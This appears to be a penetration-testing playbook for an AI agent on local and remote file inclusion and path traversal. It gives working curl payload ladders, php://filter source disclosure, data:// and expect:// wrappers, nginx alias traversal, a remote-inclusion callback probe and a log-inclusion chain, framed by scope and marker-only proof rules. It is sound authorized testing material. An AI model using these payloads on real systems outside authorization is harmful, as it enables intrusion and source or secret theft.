---
name: vuln-lfi
description: "Find and prove path traversal and file inclusion: walk a depth ladder against file-reading parameters, detect local and remote inclusion, use PHP stream wrappers to read source, and chain an inclusion primitive into the log-poisoning playbook. Marker first, then continue in scope. Triggers: 'lfi', 'local file inclusion', 'rfi', 'path traversal', 'directory traversal', 'file read', 'php filter', 'php://filter', 'wrapper', 'include', 'off-by-slash', 'nginx alias traversal', 'vuln-lfi'."
attack: [T1190, T1059]
cwe: [CWE-22, CWE-98]
wstg: [WSTG-ATHZ-01]
last_reviewed: 2026-12-15
risk: high
intensity: [stealth, balanced, aggressive]
---

# File Inclusion and Path Traversal

Covers reference-based file access: traversal out of an intended directory, inclusion of a
server-side file, PHP stream wrappers, and turning an inclusion primitive into execution. It does
not cover upload-side traversal writes (`vuln-file-upload`) or template injection (`vuln-ssti`).

## Preconditions

- Engagement initialized via `engagement-start`; target in `scope.txt`
- `kratos-tools` running through the healthy gateway — every command via `kx`
- A request the application already accepts (session cookie, API token) captured first as the
  baseline, so a later 200 is attributable to the traversal and not to authentication
- `engagement-conventions` read — marker is `pwned-<engagement_id>`

## Phases

### Phase 1 — Map file-reading parameters

Look for parameters whose values look like paths or names, then confirm the surface responds
differently to a valid vs. invalid value. Manual probing first; `arjun` only widens the candidate
list.

```bash
# baseline the endpoint
docker exec kratos-tools bash -lc 'curl -s -o /dev/null -w "%{http_code} %{size_download}\n" -b "SESSION=COOKIE" "https://TARGET/download?file=welcome.txt" | tee /workspace/logs/vuln-lfi/baseline.txt'

# candidate parameters, one value each
docker exec kratos-tools bash -lc 'for p in file page template download lang include doc view path src; do code=$(curl -s -o /dev/null -w "%{http_code}" -b "SESSION=COOKIE" "https://TARGET/download?${p}=welcome.txt"); echo "$p $code"; done | tee /workspace/logs/vuln-lfi/params.txt'
```

A parameter is interesting when the valid value returns content and an invalid one changes status,
size, or error text. Record the exact baseline size — every later comparison uses it.

### Phase 2 — Traversal ladder

Climb one rung at a time and stop at the first rung that returns a known file. Absolute paths,
Windows separators, and volume-relative paths belong in the same ladder.

```bash
docker exec kratos-tools bash -lc 'for p in "../etc/hostname" "../../etc/hostname" "../../../etc/hostname" "....//....//etc/hostname" "..%2f..%2f..%2fetc%2fhostname" "..%252f..%252f..%252fetc%252fhostname" "/etc/hostname" "..\\..\\windows\\win.ini" "C:\\Windows\\win.ini"; do body=$(curl -s -b "SESSION=COOKIE" --get --data-urlencode "file=$p" "https://TARGET/download"); echo "== $p"; echo "$body" | head -3; done | tee /workspace/logs/vuln-lfi/ladder.txt'
```

Interpretation:

- `/etc/hostname` content = traversal to absolute root
- `win.ini` markers = Windows target; adjust the ladder
- uniform error page = parameter sanitised or resolved against a fixed root
- size change with no content = file read but rendered elsewhere; look at the response body and
  download headers

### Phase 3 — Inclusion, not just traversal

Traversal reads a file; inclusion executes or parses it. Distinguish the two by asking the endpoint
to load something that renders (`/etc/passwd` echoed vs. parsed) or by pointing at a page fragment
that changes layout.

```bash
# relative inclusion of a local file the app owns
docker exec kratos-tools bash -lc 'curl -s -b "SESSION=COOKIE" "https://TARGET/render?page=../../../../etc/hostname" | tee /workspace/logs/vuln-lfi/include-local.txt'

# remote inclusion probe: point at your callback host and watch for a hit
docker exec kratos-tools bash -lc 'curl -s -o /dev/null -w "%{http_code}\n" -b "SESSION=COOKIE" "https://TARGET/render?page=https://CALLBACK/pwned-ENGID.txt"'
```

Remote inclusion requires both `allow_url_include` and an egress path to your callback host. The
callback host must be listed as `service:<fqdn>` in the engagement scope — it is reachable but is
never a target.

### Phase 4 — PHP wrappers

When the target is PHP, wrappers turn a read into source disclosure without needing a shell.
`convert.base64-encode` survives binary content and avoids breaking the response on quotes.

```bash
# read application source, base64 wrapped, then decode locally
docker exec kratos-tools bash -lc 'curl -s -b "SESSION=COOKIE" --get --data-urlencode "file=php://filter/convert.base64-encode/resource=index.php" "https://TARGET/download" | base64 -d 2>/dev/null | head -40 | tee /workspace/logs/vuln-lfi/wrapper-index.txt'

# other wrappers worth one probe each, only where the ladder already worked
# php://filter/convert.base64-encode/resource=../config/database.php
# data://text/plain;base64,<payload>       (execution - Continue first)
# expect://id                              (rare, needs the extension)
```

Filter chains that reach code execution are a large payload and a large blast radius. Treat them as
a continuation, not a default probe: prove the read first, then decide.

### Phase 5 — Off-by-slash and alias traversal

Misconfigured `alias` directives let `/static../` escape the intended prefix. This bypasses
per-path access controls even when the application layer looks correct.

```bash
docker exec kratos-tools bash -lc 'for v in "static../" "static..%2f" "assets../..%2f"; do echo "== $v"; curl -s -o /dev/null -w "%{http_code} %{size_download}\n" "https://TARGET/${v}etc/hostname"; done | tee /workspace/logs/vuln-lfi/alias.txt'
```

### Phase 6 — Chain to the log-poisoning playbook

The classic chain is: write a marker into a log the application can include, then include it. Do not
invent the poisoning half here — `vuln-log-injection` owns it, including the `log-lines.txt`
evidence contract and the rule that poisoned lines are left in place.

The join is a single inclusion of the log path the poisoning phase recorded:

```bash
docker exec kratos-tools bash -lc 'curl -s -b "SESSION=COOKIE" --get --data-urlencode "file=/var/log/apache2/access.log" "https://TARGET/download" | grep -o "pwned-ENGID" | head -1'
```

### Phase 7 — Containment

Read only what the finding requires: the proof file, the source file that explains the bug, and the
configuration line that made it reachable. Do not walk the filesystem collecting data.

## Expected output

- The parameter, the exact payload that worked, and the traversal depth required
- Whether the primitive is read-only traversal, inclusion, or wrapper-based source disclosure
- The log path and offset recorded by the poisoning phase, when the chain completes
- Where the finding stops: a readable system file, source disclosure, or a marker through inclusion

## Evidence

Save under `.pentest/engagement/<target>/evidence/vuln-lfi-<object-or-param>/`:

- `request.txt` / `response.txt` — the exact pair for the successful rung
- `ladder.txt`, `params.txt`, `alias.txt`, `wrapper-*.txt` — raw tool output, unedited
- `README.md` — command lines, the rung that worked, and one paragraph of interpretation
- `log-lines.txt` — only when the chain uses `vuln-log-injection`; owned by that playbook

Append to `findings.md` with class `vuln-lfi`, CVSS vector, and the working payload.

## PoC

**Marker first: prove the read, then prove the include.**

- Read proof: the traversal rung returns `/etc/hostname` (or an equivalent harmless file) verbatim
- Source proof: `php://filter/convert.base64-encode` returns decodable application source
- Include proof: a file containing `pwned-<engagement_id>` renders through the parameter

A read is the finding. Execution is a separate decision with its own blast radius.

**E3 artifact without exfiltration:** prove arbitrary read with the file's **sha256 and size**, plus
the first 16 bytes of a file the test account cannot otherwise reach. The hash proves the read; the
content stays on the target.

## Continuation

| Capability reached | Route | Condition |
|---|---|---|
| Include-to-execution (log, session file, upload, wrapper chain) | `vuln-rce` | target in `scope.txt`; blast radius and rollback recorded |
| Log poisoning to make a file includable | `vuln-log-injection` | callback host declared as `service:` if OOB is needed |
| Upload a file, then include it | `vuln-file-upload` | in scope; cleanup of the uploaded file recorded |
| Source disclosure beyond the proving file | `report-generation` as finding | reading is scoped to what the finding needs |

## Next phase

- → `vuln-log-injection` when the inclusion target is a log
- → `vuln-rce` when inclusion executes attacker-controlled content
- → `report-generation` when the depth of the finding is established

## Definition of done

- [ ] Traversal depth ladder and wrapper/log-poison condition recorded; file-read proof limited to a harmless marker file.
- [ ] Scope-cited evidence under `evidence/` and an entry in `findings.md` (or a recorded negative probe); coverage state updated.

## Limitations

- File reads limited to harmless proof; wrapper/log-poison chain needs continuation; include paths vary by server configuration.

## References

- OWASP WSTG — Testing Directory Traversal / File Include: https://owasp.org/www-project-web-security-testing-guide/
- PortSwigger — File path traversal: https://portswigger.net/web-security/file-path-traversal
- PHP — Supported protocols and wrappers: https://www.php.net/manual/en/wrappers.php
- PHP — `php://` wrappers: https://www.php.net/manual/en/wrappers.php.php
